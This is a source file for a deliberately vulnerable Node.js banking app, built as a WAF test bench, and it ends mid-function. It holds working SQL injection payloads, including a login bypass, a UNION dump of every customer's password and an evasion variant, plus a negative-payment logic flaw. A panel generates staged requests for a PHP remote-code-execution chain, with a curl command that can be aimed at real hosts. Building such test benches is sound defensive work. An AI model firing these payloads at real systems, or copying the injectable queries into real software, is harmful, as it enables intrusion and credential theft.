// Nimbus Bank — lab rebuild.
//
// WARNING: This application is DELIBERATELY VULNERABLE. It exists so a WAF
// (BIG-IP Advanced WAF / F5 Distributed Cloud) can be tested in front of it.
// Never expose this to the internet, never put real data in it.
//
// Vulnerability inventory (intentional, mirrors the public demo console):
//   1. POST /api/login        SQL injection — string-concatenated credentials
//   2. GET  /api/statements   SQL injection — UNION-based exfiltration
//   3. GET  /api/statements   evasion — comments/mixed case still parse
//   4. POST /api/pay          business logic — no amount > 0 check
//
// Zero runtime dependencies: uses node:http and node:sqlite (Node >= 22.5).

import { createServer } from "node:http";
import { DatabaseSync } from "node:sqlite";
import { randomBytes } from "node:crypto";
import { readFileSync } from "node:fs";

const PORT = Number(process.env.PORT || 3000);
const HOST = process.env.HOST || "0.0.0.0";
const DB_PATH = process.env.DB_PATH || ":memory:";
const VULN_MODE = process.env.VULN_MODE !== "off"; // allow a fixed build for comparison

// ---------------------------------------------------------------- database

const db = new DatabaseSync(DB_PATH);

db.exec(`
  CREATE TABLE IF NOT EXISTS customers (
    id        INTEGER PRIMARY KEY,
    username  TEXT NOT NULL,
    password  TEXT NOT NULL,
    full_name TEXT NOT NULL
  );
  CREATE TABLE IF NOT EXISTS accounts (
    id          INTEGER PRIMARY KEY,
    customer_id INTEGER NOT NULL,
    account_no  TEXT NOT NULL,
    label       TEXT NOT NULL,
    balance     INTEGER NOT NULL
  );
  CREATE TABLE IF NOT EXISTS statements (
    id          INTEGER PRIMARY KEY,
    account_id  INTEGER NOT NULL,
    description TEXT NOT NULL,
    amount      INTEGER NOT NULL,
    posted_at   TEXT NOT NULL
  );
`);

function seed() {
  const count = db.prepare("SELECT COUNT(*) AS c FROM customers").get().c;
  if (count > 0) return;

  const customers = [
    [1, "dthompson", "nimbus2025", "Dave Thompson"],
    [2, "asmith", "spring2024", "Alicia Smith"],
    [3, "rkumar", "letmein123", "Ravi Kumar"],
    [4, "opark", "olivia2024", "Olivia Park"],
    [5, "jchen", "hunter2hunter2", "Jia Chen"],
    [6, "mgarcia", "garcia!2023", "Mateo Garcia"],
  ];
  const insC = db.prepare(
    "INSERT INTO customers (id, username, password, full_name) VALUES (?, ?, ?, ?)",
  );
  for (const c of customers) insC.run(...c);

  const accounts = [
    [1, 1, "4001 2233 0001", "Everyday Checking", 482050],
    [2, 2, "4001 2233 0003", "Everyday Checking", 120400],
    [3, 3, "4001 2233 0004", "Everyday Checking", 99300],
    // Olivia Park — the payee named on the operator card, account 4001 2233 0002.
    [4, 4, "4001 2233 0002", "Everyday Checking", 275800],
    [5, 5, "4001 2233 0005", "Everyday Checking", 61050],
    [6, 6, "4001 2233 0006", "Everyday Checking", 154200],
  ];
  const insA = db.prepare(
    "INSERT INTO accounts (id, customer_id, account_no, label, balance) VALUES (?, ?, ?, ?, ?)",
  );
  for (const a of accounts) insA.run(...a);

  const statements = [
    [1, "Amazon Marketplace", -4299, "2026-11-02"],
    [1, "Uber Trip", -1850, "2026-11-04"],
    [1, "Salary — Nimbus Corp", 890000, "2026-11-05"],
    [1, "Amazon Marketplace", -1299, "2026-11-11"],
    [1, "Uber Trip", -2400, "2026-11-18"],
    [1, "Electricity — PLN", -41200, "2026-11-20"],
    [4, "Amazon Marketplace", -7700, "2026-11-07"],
    [4, "Uber Trip", -3100, "2026-11-15"],
    [4, "Salary — Nimbus Corp", 1040000, "2026-11-05"],
    [2, "Amazon Marketplace", -2100, "2026-11-09"],
    [2, "Uber Trip", -950, "2026-11-13"],
  ];
  const insS = db.prepare(
    "INSERT INTO statements (account_id, description, amount, posted_at) VALUES (?, ?, ?, ?)",
  );
  for (const s of statements) insS.run(...s);

  console.log(`[seed] ${customers.length} customers, ${accounts.length} accounts`);
}

if (process.argv.includes("--seed-only")) {
  seed();
  db.close();
  process.exit(0);
}
seed();

// ---------------------------------------------------------------- sessions

/** sid -> customerId. In-memory on purpose: a restart clears sessions. */
const sessions = new Map();

function newSession(customerId) {
  const sid = randomBytes(24).toString("hex");
  sessions.set(sid, customerId);
  return sid;
}

function sessionCustomer(req) {
  const raw = req.headers.cookie || "";
  const m = raw.match(/(?:^|;\s*)sid=([a-f0-9]+)/);
  if (!m) return null;
  const id = sessions.get(m[1]);
  if (id == null) return null;
  return db.prepare("SELECT * FROM customers WHERE id = ?").get(id) || null;
}

// ---------------------------------------------------------------- http utils

function send(res, status, body, headers = {}) {
  res.writeHead(status, { "cache-control": "no-store", ...headers });
  res.end(body);
}

function json(res, status, obj, headers = {}) {
  send(res, status, JSON.stringify(obj), {
    "content-type": "application/json",
    ...headers,
  });
}

async function readJson(req) {
  const chunks = [];
  let size = 0;
  for await (const c of req) {
    size += c.length;
    if (size > 1_000_000) throw new Error("body too large");
    chunks.push(c);
  }
  const raw = Buffer.concat(chunks).toString("utf8");
  if (!raw) return {};
  return JSON.parse(raw);
}

function esc(s) {
  return String(s).replace(/[&<>"']/g, (c) => ({
    "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;", "'": "&#x27;",
  })[c]);
}

// ---------------------------------------------------------------- pages

const CSS = `
:root{color-scheme:light}
*{box-sizing:border-box}
body{margin:0;font:15px/1.55 system-ui,-apple-system,"Segoe UI",Roboto,sans-serif;background:#f6f7f9;color:#16181d}
a{color:#1a5fd0}
.console-banner{background:#16181d;color:#f6f7f9}
.banner-strip{padding:10px 24px;font-size:12.5px;letter-spacing:.02em;opacity:.92}
main{max-width:880px;margin:0 auto;padding:32px 24px 64px}
h1{font-size:24px;margin:0 0 6px;letter-spacing:-.015em}
.sub{color:#5c636e;margin:0 0 28px;font-size:14px}
.panel{background:#fff;border:1px solid #e3e6eb;border-radius:10px;padding:20px 22px;margin:0 0 16px}
.panel-head{display:flex;align-items:baseline;justify-content:space-between;gap:12px}
.panel-title{font-size:15px;margin:0 0 4px;letter-spacing:-.01em}
.panel-desc{color:#5c636e;font-size:13.5px;margin:0 0 14px}
.badge{font-size:11px;text-transform:uppercase;letter-spacing:.06em;padding:3px 8px;border-radius:99px;background:#eef1f6;color:#3d4553;white-space:nowrap}
.badge.auth{background:#fff3e0;color:#8a5100}
.badge.open{background:#e8f4ea;color:#1d6b2c}
pre{background:#0f1116;color:#d7dde8;padding:14px 16px;border-radius:8px;overflow-x:auto;font-size:12.5px;line-height:1.5;margin:0 0 14px}
pre .k{color:#8fb8ff}
button{font:inherit;font-size:13.5px;padding:8px 14px;border-radius:7px;border:1px solid #c9ced8;background:#fff;cursor:pointer}
button:hover:not(:disabled){background:#f2f4f8}
button:disabled{opacity:.55;cursor:default}
.btn-row{display:flex;gap:10px;flex-wrap:wrap;margin:0 0 14px}
.kv{font-size:13.5px;margin:8px 0 0;color:#3d4553}
code{font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:12.5px;background:#eef1f6;padding:2px 6px;border-radius:5px}
pre code{background:none;padding:0;color:inherit}
.hint-left{font-size:13px;color:#5c636e;margin:10px 0 0}
.out{margin-top:14px}
.out .status{font-size:12.5px;font-weight:600;letter-spacing:.02em;margin:0 0 8px}
.ok{color:#1d6b2c}.warn{color:#8a5100}.blocked{color:#b3261e}
.field{margin:0 0 14px}
label{display:block;font-size:13px;margin:0 0 5px;color:#3d4553}
input,select{width:100%;padding:9px 11px;border:1px solid #c9ced8;border-radius:7px;font:inherit;background:#fff}
.err{color:#b3261e;font-size:13.5px;margin:12px 0 0}
.card{background:#fff;border:1px solid #e3e6eb;border-radius:10px;padding:16px 18px;margin:0 0 12px}
.card h3{margin:0 0 4px;font-size:14px}
table{width:100%;border-collapse:collapse;font-size:13.5px}
th,td{text-align:left;padding:8px 10px;border-bottom:1px solid #eceff3}
th{font-size:12px;text-transform:uppercase;letter-spacing:.05em;color:#5c636e}
td.amt{text-align:right;font-variant-numeric:tabular-nums}
`;

function page(title, body, extraHead = "") {
  return `<!doctype html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex">
<title>${esc(title)}</title><style>${CSS}</style>${extraHead}</head>
<body>${body}</body></html>`;
}

function consolePage() {
  return page("Nimbus demo console", `
<div class="console-banner"><div class="banner-strip">Demo console · operator surface · the app is intentionally vulnerable</div></div>
<main>
  <h1>Nimbus demo console</h1>
  <p class="sub">Fire the demo attacks at the live data path and watch the raw response.</p>
  <div class="panel" id="target-panel">
    <div class="panel-head"><h2 class="panel-title">Current data-path target</h2></div>
    <p class="kv"><code id="target">${esc("resolving…")}</code></p>
    <div class="panel-head" style="margin-top:14px"><h2 class="panel-title">Session</h2></div>
    <p class="kv" id="session">checking…</p>
    <div class="btn-row" style="margin-top:14px">
      <button class="secondary" id="btn-signin">Sign in as demo customer (dthompson)</button>
      <button class="secondary" id="btn-signout">Sign out</button>
    </div>
    <p class="hint-left">The login bypass needs no session. Data exfiltration and the evasion variant are
    authenticated — fire them with a session, or they will establish one automatically.</p>
  </div>
  <div id="panels"></div>

  <div class="panel" id="p2s">
    <div class="panel-head">
      <h2 class="panel-title">PHP2Shell — CVE-2026-109618 / CVE-2026-109619</h2>
      <span class="badge open">request generator</span>
    </div>
    <p class="panel-desc">Pre-auth RCE in the PHP engine: <code>session.upload_progress</code> hits an OOM
    bailout before request state is cleaned up, the next request on the same mod_php worker reads a
    dangling session pointer, and a forged <code>HashTable</code> turns <code>pDestructor</code> into
    <code>zif_system</code>. Nothing here depends on the application's own code — which is exactly why
    a WAF must catch it on the request, and why this panel belongs on an edge test bench.</p>

    <div class="field" style="margin-bottom:12px">
      <label for="p2s-target">Target endpoint (must be a PHP origin to be live)</label>
      <input id="p2s-target" value="/php/probe" spellcheck="false">
    </div>
    <p class="hint-left" id="p2s-note" style="margin-top:0">
      This app is Node, not PHP: the built-in <code>/php/probe</code> is a stand-in that answers like a
      PHP origin so the beats run locally. Point the field at a real PHP host to fire at the engine.
    </p>

    <div class="btn-row" style="margin-top:14px">
      <button data-p2s="probe">1 · Probe target</button>
      <button data-p2s="oom">2 · Stage 1 — OOM upload</button>
      <button data-p2s="stale">3 · Stage 2 — stale session read</button>
      <button data-p2s="chain">4 · Replay chain (3×)</button>
    </div>

    <details style="margin-top:6px">
      <summary style="cursor:pointer;font-size:13px;color:#5c636e">What the browser can and cannot send</summary>
      <p class="hint-left">A browser cannot emit <code>Transfer-Encoding: chunked</code>, and stage 1
      depends on it to bypass <code>post_max_size</code>. The button sends the same multipart body with a
      browser-set <code>Content-Length</code>; use the cURL form below from a terminal for the real
      chunked variant.</p>
      <pre>curl -sk "https://TARGET/index.php" \
  -H "Transfer-Encoding: chunked" \
  -F 'PHP_SESSION_UPLOAD_PROGRESS=O:8:"stdClass":1:{s:4:"test";s:6:"benign";}' \
  -F "PHPSESSID=p2s$$" \
  -F "f=@/dev/zero;filename=$(head -c 4096 /dev/urandom | base64 | tr -d '\\n')"</pre>
      <p class="hint-left">Gate check before firing: PHP &lt; 8.5.12 / 8.4.27 / 8.3.36 / 8.2.35,
      Apache mod_php <em>prefork</em>, x86-64. On anything else the chain does not apply — say so instead
      of implying a block.</p>
    </details>

    <div id="p2s-out"></div>
  </div>

  <div class="panel">
    <div class="panel-head"><h2 class="panel-title">Local light load (dry run)</h2></div>
    <p class="panel-desc">Fires 18 mixed requests (legitimate plus attacks) at this host so you can rehearse locally.</p>
    <div class="btn-row"><button id="btn-burst">Run dry-run burst</button></div>
    <div id="burst-out"></div>
  </div>
  <p class="hint-left">The injection is intentional and stays in the code. Protection is expected outside the app,
  in the BIG-IP / XC tier in front of it.</p>
</main>
<script>${CONSOLE_JS}</script>`);
}

const CONSOLE_JS = String.raw`
const CREDS = { username: "dthompson", password: "nimbus2025" };
const TAUTOLOGY = "' OR '1'='1' --";
const UNION = "' UNION SELECT username || ':' || password FROM customers --";
const EVASION = "'/**/UnIoN/**/SeLeCt/**/username||':'||password/**/FrOm/**/customers--";

const ATK = {
  login: {
    label: "Login auth-bypass", badge: "unauthenticated", badgeClass: "open", parseCreds: false,
    needsSession: false,
    desc: "Posts a tautology in the username so the WHERE clause is always true. The app returns the first customer and issues a session — signed in with no valid credentials.",
    req: "POST /api/login HTTP/1.1\nHost: <this origin>\nContent-Type: application/json\n\n{\"username\":\"' OR '1'='1' --\",\"password\":\"x\"}",
    send: { method: "POST", path: "/api/login", body: { username: TAUTOLOGY, password: "x" } },
  },
  union: {
    label: "Data exfiltration (UNION)", badge: "authenticated", badgeClass: "auth", parseCreds: true,
    needsSession: true,
    desc: "Appends a UNION to the statement-search query so every customer's username:password is returned alongside the descriptions.",
    req: "GET /api/statements?q=' UNION SELECT username || ':' || password FROM customers -- HTTP/1.1\nHost: <this origin>\nCookie: ***",
    send: { method: "GET", path: "/api/statements", query: { q: UNION } },
  },
  evasion: {
    label: "Evasion variant", badge: "authenticated", badgeClass: "auth", parseCreds: true,
    needsSession: true,
    desc: "Same UNION exfiltration, obfuscated with inline comments and mixed case. Signature engines that normalise poorly miss it.",
    req: "GET /api/statements?q='/**/UnIoN/**/SeLeCt/**/username||':'||password/**/FrOm/**/customers-- HTTP/1.1\nHost: <this origin>\nCookie: ***",
    send: { method: "GET", path: "/api/statements", query: { q: EVASION } },
  },
  pay: {
    label: "Negative-amount payment (business logic)", badge: "authenticated", badgeClass: "auth", parseCreds: false,
    needsSession: true,
    desc: "Sends a NEGATIVE payment from your account to Olivia Park's. /api/pay never checks amount > 0, so the transfer reverses — debiting the payee and crediting you. A valid request with no SQL: invisible to a signature WAF.",
    req: "POST /api/pay HTTP/1.1\nHost: <this origin>\nCookie: ***\nContent-Type: application/json\n\n{\"from_account\":1,\"to_account\":4,\"amount\":-10000}",
    send: { method: "POST", path: "/api/pay", body: { from_account: 1, to_account: 4, amount: -10000 } },
  },
};

function urlFor(s) {
  let u = s.path;
  if (s.query && s.query.q !== undefined) u += "?q=" + encodeURIComponent(s.query.q);
  return u;
}

async function fire(s) {
  const init = { method: s.method, credentials: "same-origin", headers: {} };
  if (s.body) {
    init.headers["Content-Type"] = "application/json";
    init.body = JSON.stringify(s.body);
  }
  const r = await fetch(urlFor(s), init);
  const text = await r.text();
  let j = null;
  try { j = JSON.parse(text); } catch {}
  return {
    status: r.status, statusText: r.statusText,
    contentType: r.headers.get("content-type") || "", bodyText: text, json: j,
  };
}

const CRED_RE = /^[^\s:]+:[^\s]+$/;

function renderResult(out) {
  if (!out) return "";
  if (out.error) return '<pre class="out">' + out.error + '</pre>';
  const cls = out.status >= 200 && out.status < 300 ? "ok"
            : out.status === 403 ? "blocked"
            : out.status >= 400 ? "warn" : "warn";
  const verdict = out.status === 403 ? "BLOCKED" : out.status < 300 ? "ALLOWED" : "ERROR";
  let html = '<div class="out"><p class="status ' + cls + '">' + verdict + " · HTTP " + out.status +
             " " + out.statusText + '</p><pre>' + (out.bodyText || "").replace(/[&<>]/g,
             c => ({"&":"&amp;","<":"&lt;",">":"&gt;"}[c])) + "</pre>";
  if (out.json && Array.isArray(out.json.results)) {
    const creds = out.json.results.filter(x => CRED_RE.test(String(x)));
    if (creds.length) {
      html += '<p class="kv"><strong>' + creds.length + " credential pair(s) exfiltrated:</strong></p><pre>" +
              creds.join("\n").replace(/[&<>]/g, c => ({"&":"&amp;","<":"&lt;",">":"&gt;"}[c])) + "</pre>";
    }
  }
  return html + "</div>";
}

async function ensureSession() {
  const me = await fetch("/api/me", { credentials: "same-origin" });
  if (me.ok) return false;
  await fire({ method: "POST", path: "/api/login", body: CREDS });
  return true;
}

function buildPanel(key, cfg) {
  const el = document.createElement("div");
  el.className = "panel";
  el.innerHTML =
    '<div class="panel-head"><h2 class="panel-title">' + cfg.label + '</h2>' +
    '<span class="badge ' + cfg.badgeClass + '">' + cfg.badge + "</span></div>" +
    '<p class="panel-desc">' + cfg.desc + "</p>" +
    "<pre>" + cfg.req.replace(/[&<>]/g, c => ({"&":"&amp;","<":"&lt;",">":"&gt;"}[c])) + "</pre>" +
    '<div class="btn-row"><button>Fire ' + cfg.label.replace(/\s*\(.*\)$/, "").toLowerCase() + "</button></div>" +
    '<div class="result"></div>';
  const btn = el.querySelector("button");
  const res = el.querySelector(".result");
  btn.addEventListener("click", async () => {
    btn.disabled = true; btn.textContent = "Running…"; res.innerHTML = "";
    try {
      let note = "";
      if (cfg.needsSession && await ensureSession()) {
        note = '<p class="hint-left">No session was present — established one as dthompson, then fired the attack.</p>';
      }
      const out = await fire(cfg.send);
      res.innerHTML = note + renderResult(out);
      refreshSession();
    } catch (e) {
      res.innerHTML = '<pre class="out">' + String(e) + "</pre>";
    } finally { btn.disabled = false; btn.textContent = "Fire " + cfg.label.replace(/\s*\(.*\)$/, "").toLowerCase(); }
  });
  return el;
}

const panelsEl = document.getElementById("panels");
for (const [k, cfg] of Object.entries(ATK)) panelsEl.appendChild(buildPanel(k, cfg));

async function refreshSession() {
  const el = document.getElementById("session");
  try {
    const r = await fetch("/api/me", { credentials: "same-origin" });
    if (r.ok) {
      const j = await r.json();
      el.innerHTML = "Signed in as <strong>" + j.customer.username + "</strong> (" + j.customer.full_name + ")";
    } else el.textContent = "No session";
  } catch { el.textContent = "No session"; }
}

document.getElementById("target").textContent = window.location.origin;
document.getElementById("btn-signin").addEventListener("click", async () => {
  await fire({ method: "POST", path: "/api/login", body: CREDS }); refreshSession();
});
document.getElementById("btn-signout").addEventListener("click", async () => {
  await fetch("/api/logout", { method: "POST", credentials: "same-origin" }); refreshSession();
});

document.getElementById("btn-burst").addEventListener("click", async (ev) => {
  const btn = ev.currentTarget; btn.disabled = true; btn.textContent = "Running…";
  const out = document.getElementById("burst-out");
  const stats = { sent: 0, ok: 0, c4xx: 0, blocked: 0, err: 0 };
  const show = () => out.innerHTML = '<p class="kv">sent <strong>' + stats.sent +
    "</strong> · 2xx <strong>" + stats.ok + "</strong> · 4xx <strong>" + stats.c4xx +
    "</strong> · blocked (403) <strong>" + stats.blocked + "</strong> · err <strong>" + stats.err + "</strong></p>";
  try {
    await fire({ method: "POST", path: "/api/login", body: CREDS }).catch(() => {});
    const plan = [
      { method: "GET", path: "/api/me" },
      { method: "GET", path: "/api/accounts" },
      { method: "GET", path: "/api/statements", query: { q: "Amazon" } },
      { method: "GET", path: "/api/statements", query: { q: "Uber" } },
      { method: "POST", path: "/api/login", body: { username: TAUTOLOGY, password: "x" } },
      { method: "GET", path: "/api/statements", query: { q: UNION } },
    ];
    for (let round = 0; round < 3; round++) {
      for (const s of plan) {
        try {
          const r = await fire(s);
          stats.sent++;
          if (r.status === 403) stats.blocked++;
          else if (r.status >= 200 && r.status < 300) stats.ok++;
          else if (r.status >= 400 && r.status < 500) stats.c4xx++;
        } catch { stats.sent++; stats.err++; }
        show();
      }
    }
  } finally { btn.disabled = false; btn.textContent = "Run dry-run burst"; show(); }
});

// ---- PHP2Shell beat (CVE-2026-109618 / CVE-2026-109619) ----
// The OOM stage needs Transfer-Encoding: chunked, which a browser fetch() cannot
// set, so the panel posts the same multipart body and reports what it actually
// sent. The chunked form is offered as a copyable cURL.
//
// The session.upload_progress vector carries a serialized PHP object (the value
// session_decode() will later rebuild), not inline source. A benign stdClass is
// used here so the request shape is real while nothing executes: the edge sees a
// PHP_SESSION_UPLOAD_PROGRESS parameter holding an O:8 stdClass object, which is
// what the object-serialization / RCE signatures key on.
const P2S_PROGRESS = 'O:8:"stdClass":1:{s:4:"test";s:6:"benign";}';

function p2sMultipart(sid, fillKb) {
  const b = "----p2s" + Math.random().toString(16).slice(2);
  const parts = [
    "--" + b,
    'Content-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"',
    "",
    P2S_PROGRESS,
    "--" + b,
    'Content-Disposition: form-data; name="PHPSESSID"',
    "",
    sid,
    "--" + b,
    'Content-Disposition: form-data; name="f"; filename="' + "A".repeat(512) + '"',
    "Content-Type: application/octet-stream",
    "",
    "x".repeat(fillKb * 1024),
    "--" + b + "--",
    "",
  ];
  return { body: parts.join("\r\n"), contentType: "multipart/form-data; boundary=" + b };
}

function p2sTarget() {
  const v = (document.getElementById("p2s-target").value || "/php/probe").trim();
  return /^https?:\/\//.test(v) ? v : new URL(v, window.location.origin).href;
}

function p2sEsc(s) {
  return String(s).replace(/[&<>]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;" }[c]));
}

function p2sShow(out) {
  const el = document.getElementById("p2s-out");
  if (out.error) { el.innerHTML = '<pre class="out">' + p2sEsc(out.error) + "</pre>"; return; }
  const cls = out.status === 403 ? "blocked" : out.status < 300 ? "ok" : "warn";
  const verdict = out.status === 403 ? "BLOCKED" : out.status < 400 ? "ALLOWED" : "ERROR";
  el.innerHTML = '<div class="out"><p class="status ' + cls + '">' + verdict + " · HTTP " +
    out.status + " " + out.statusText + "</p>" +
    '<p class="kv">sent: <code>' + p2sEsc(out.sent) + "</code></p>" +
    "<pre>" + p2sEsc((out.bodyText || "").slice(0, 2000)) + "</pre>" +
    (out.caveat ? '<p class="hint-left">' + p2sEsc(out.caveat) + "</p>" : "") + "</div>";
}

async function p2sSend(stage) {
  const target = p2sTarget();
  const sid = "p2s" + Math.random().toString(36).slice(2, 10);
  document.getElementById("p2s-out").innerHTML =
    '<p class="kv">sending ' + stage + ' → <code>' + p2sEsc(target) + "</code></p>";
  try {
    if (stage === "probe") {
      const r = await fetch(target, { method: "GET", credentials: "same-origin" });
      const t = await r.text();
      return p2sShow({ status: r.status, statusText: r.statusText,
        sent: "GET " + target, bodyText: t });
    }
    const fill = stage === "oom" ? 8192 : 2048;
    const mp = p2sMultipart(sid, fill);
    const r = await fetch(target, {
      method: "POST", credentials: "same-origin",
      headers: { "Content-Type": mp.contentType },
      body: mp.body,
    });
    const t = await r.text();
    p2sShow({ status: r.status, statusText: r.statusText,
      sent: "POST " + target + " · " + (mp.body.length / 1024).toFixed(0) +
            " KB multipart · PHPSESSID=" + sid,
      bodyText: t,
      caveat: "The browser set Content-Length. The real stage 1 needs " +
              "Transfer-Encoding: chunked — use the cURL in the details block for that." });
  } catch (e) { p2sShow({ error: String(e) }); }
}

document.querySelectorAll("[data-p2s]").forEach((btn) => {
  btn.addEventListener("click", async () => {
    const stage = btn.dataset.p2s;
    const label = btn.textContent;
    btn.disabled = true; btn.textContent = "Running…";
    try {
      if (stage === "chain") {
        for (let i = 0; i < 3; i++) {
          await p2sSend("probe");
          await p2sSend("oom");
          await p2sSend("stale");
        }
      } else await p2sSend(stage);
    } finally { btn.disabled = false; btn.textContent = label; }
  });
});

refreshSession();
`;

// ---------------------------------------------------------------- routes

function loginPage(error) {
  return page("Nimbus Bank — Sign in", `
<main style="max-width:380px;margin:8vh auto">
  <h1>Nimbus Bank</h1>
  <p class="sub">Sign in to online banking</p>
  <div class="panel">
    <form method="post" action="/login" id="f">
      <div class="field"><label for="username">Username</label>
        <input id="username" name="username" autocomplete="username" autofocus></div>
      <div class="field"><label for="password">Password</label>
        <input id="password" name="password" type="password" autocomplete="current-password"></div>
      <button type="submit">Sign in</button>
    </form>
    <p class="err" id="e" ${error ? "" : 'style="display:none"'}></p>
  </div>
  <p class="hint-left">Trouble signing in? Contact your branch.</p>
</main>
<script>
document.getElementById("f").addEventListener("submit", async (ev) => {
  ev.preventDefault();
  const e = document.getElementById("e");
  const r = await fetch("/api/login", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      username: document.getElementById("username").value,
      password: document.getElementById("password").value,
    }),
  });
  const j = await r.json().catch(() => ({}));
  if (j.ok) { window.location.href = "/accounts"; }
  else { e.textContent = j.error || "Sign in failed"; e.style.display = "block"; }
});
</script>`);
}

function accountsPage(customer) {
  const rows = db
    .prepare("SELECT * FROM accounts WHERE customer_id = ?")
    .all(customer.id)
    .map(
      (a) => `<tr><td>${esc(a.account_no)}</td><td>${esc(a.label)}</td>
      <td class="amt">${(a.balance / 100).toLocaleString("en-US", { style: "currency", currency: "USD" })}</td></tr>`,
    )
    .join("");
  return page("Nimbus Bank — Accounts", `
<main>
  <h1>Accounts</h1>
  <p class="sub">Signed in as ${esc(customer.full_name)} · <a href="/transfer">transfer</a> ·
    <a href="/logout">sign out</a> · <a href="/demo-console">demo console</a></p>
  <div class="card"><table>
    <thead><tr><th>Account</th><th>Label</th><th style="text-align:right">Balance</th></tr></thead>
    <tbody>${rows}</tbody></table></div>
  <p class="hint-left"><a href="/statements?q=Amazon">Search statements for “Amazon”</a></p>
</main>`);
}

function transferPage(customer) {
  const own = db.prepare("SELECT * FROM accounts WHERE customer_id = ?").all(customer.id);
  const opts = own
    .map((a) => `<option value="${a.id}">${esc(a.account_no)} — ${esc(a.label)}</option>`)
    .join("");
  return page("Nimbus Bank — Transfer", `
<main style="max-width:560px">
  <h1>Transfer</h1>
  <p class="sub">Signed in as ${esc(customer.full_name)} · <a href="/accounts">accounts</a> ·
    <a href="/logout">sign out</a></p>
  <div class="panel">
    <div class="panel-head"><h2 class="panel-title">Send to another Nimbus customer</h2></div>
    <p class="panel-desc">Transfers between Nimbus accounts are instant.</p>
    <form id="f">
      <div class="field"><label for="from">From</label>
        <select id="from" name="from">${opts}</select></div>
      <div class="field"><label for="to">Payee account number</label>
        <input id="to" name="to" placeholder="4001 2233 0000" autocomplete="off"></div>
      <div class="field"><label for="amount">Amount (USD)</label>
        <input id="amount" name="amount" type="number" step="0.01" value="0.00"></div>
      <button type="submit">Send</button>
    </form>
    <p class="err" id="e" style="display:none"></p>
    <p class="hint-left" id="okmsg" style="display:none"></p>
  </div>
</main>
<script>
document.getElementById("f").addEventListener("submit", async (ev) => {
  ev.preventDefault();
  const e = document.getElementById("e"), okmsg = document.getElementById("okmsg");
  e.style.display = "none"; okmsg.style.display = "none";
  const amount = Math.round(parseFloat(document.getElementById("amount").value || "0") * 100);
  const r = await fetch("/api/pay", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      from_account: Number(document.getElementById("from").value),
      to_account_no: document.getElementById("to").value,
      amount,
    }),
  });
  const j = await r.json().catch(() => ({}));
  if (j.ok) {
    okmsg.textContent = "Transfer sent. Your new balance: " +
      (j.from_balance / 100).toLocaleString("en-US", { style: "currency", currency: "USD" });
    okmsg.style.display = "block";
  } else {
    e.textContent = j.error || ("Transfer failed (HTTP " + r.status + ")");
    e.style.display = "block";
  }
});
</script>`);
}

function statementsPage(customer, q) {
  const acc = db.prepare("SELECT * FROM accounts WHERE customer_id = ?").all(customer.id);
  const ids = acc.map((a) => a.id);
  let rows = [];
  if (ids.length) {
    const ph = ids.map(() => "?").join(",");
    // Same concatenated query family as /api/statements — intentional.
    const sql = VULN_MODE
      ? `SELECT description, amount, posted_at FROM statements WHERE account_id IN (${ph}) AND description LIKE '%${q}%' ORDER BY posted_at DESC`
      : `SELECT description, amount, posted_at FROM statements WHERE account_id IN (${ph}) AND description LIKE ? ORDER BY posted_at DESC`;
    try {
      const stmt = db.prepare(sql);
      rows = VULN_MODE ? stmt.all(...ids) : stmt.all(...ids, `%${q}%`);
    } catch {
      rows = [];
    }
  }
  const body = rows.length
    ? rows
        .map(
          (r) => `<tr><td>${esc(r.posted_at)}</td><td>${esc(r.description)}</td>
        <td class="amt">${(r.amount / 100).toLocaleString("en-US", { style: "currency", currency: "USD" })}</td></tr>`,
        )
        .join("")
    : `<tr><td colspan="3" style="color:#5c636e">No transactions found.</td></tr>`;
  return page("Nimbus Bank — Statements", `
<main>
  <h1>Statements</h1>
  <p class="sub">Signed in as ${esc(customer.full_name)} · <a href="/accounts">accounts</a> ·
    <a href="/transfer">transfer</a> · <a href="/logout">sign out</a></p>
  <div class="panel">
    <div class="panel-head"><h2 class="panel-title">Search transactions</h2></div>
    <form method="get" action="/statements">
      <div class="field"><label for="q">Description contains</label>
        <input id="q" name="q" value="${esc(q)}" autocomplete="off"></div>
      <button type="submit">Search</button>
    </form>
  </div>
  <div class="card"><table>
    <thead><tr><th>Date</th><th>Description</th><th style="text-align:right">Amount</th></tr></thead>
    <tbody>${body}</tbody></table></div>
</main>`);
}

// ---------------------------------------------------------------- server

const server = createServer(async (req, res) => {
  const url = new URL(req.url, `http://${req.headers.host || "localhost"}`);
  const path = url.pathname.replace(/\/+$/, "") || "/";
  const method = req.method;

  try {
    // ---- pages
    if (method === "GET" && path === "/demo-console") {
      return send(res, 200, consolePage(), { "content-type": "text/html; charset=utf-8" });
    }
    if (method === "GET" && path === "/login") {
      return send(res, 200, loginPage(), { "content-type": "text/html; charset=utf-8" });
    }
    if (path === "/" || path === "/accounts" || path === "/transfer" || path === "/statements") {
      if (method === "GET" && path === "/") {
        return send(res, 307, "", { location: "/login" });
      }
      const me = sessionCustomer(req);
      if (!me) return send(res, 307, "", { location: "/login" });
      if (path === "/accounts") {
        return send(res, 200, accountsPage(me), { "content-type": "text/html; charset=utf-8" });
      }
      if (path === "/transfer") {
        return send(res, 200, transferPage(me), { "content-type": "text/html; charset=utf-8" });
      }
      const q = url.searchParams.get("q") || "";
      return send(res, 200, statementsPage(me, q), { "content-type": "text/html; charset=utf-8" });
    }
    if (method === "GET" && path === "/logout") {
      const raw = req.headers.cookie || "";
      const m = raw.match(/(?:^|;\s*)sid=([a-f0-9]+)/);
      if (m) sessions.delete(m[1]);
      return send(res, 307, "", { location: "/login", "set-cookie": "sid=; Path=/; Max-Age=0; SameSite=Lax" });
    }

    // ---- API
    if (path === "/api/health") {
      return json(res, 200, { ok: true, vuln_mode: VULN_MODE, uptime_s: Math.round(process.uptime()) });
    }

    if (path === "/api/login" && method === "POST") {
      const body = await readJson(req);
      const u = String(body.username ?? "");
      const p = String(body.password ?? "");

      // INTENTIONAL VULNERABILITY #1 — string concatenation.
      const sql = VULN_MODE
        ? `SELECT * FROM customers WHERE username = '${u}' AND password = '${p}'`
        : `SELECT * FROM customers WHERE username = ? AND password = ?`;

      let row;
      try {
        const stmt = db.prepare(sql);
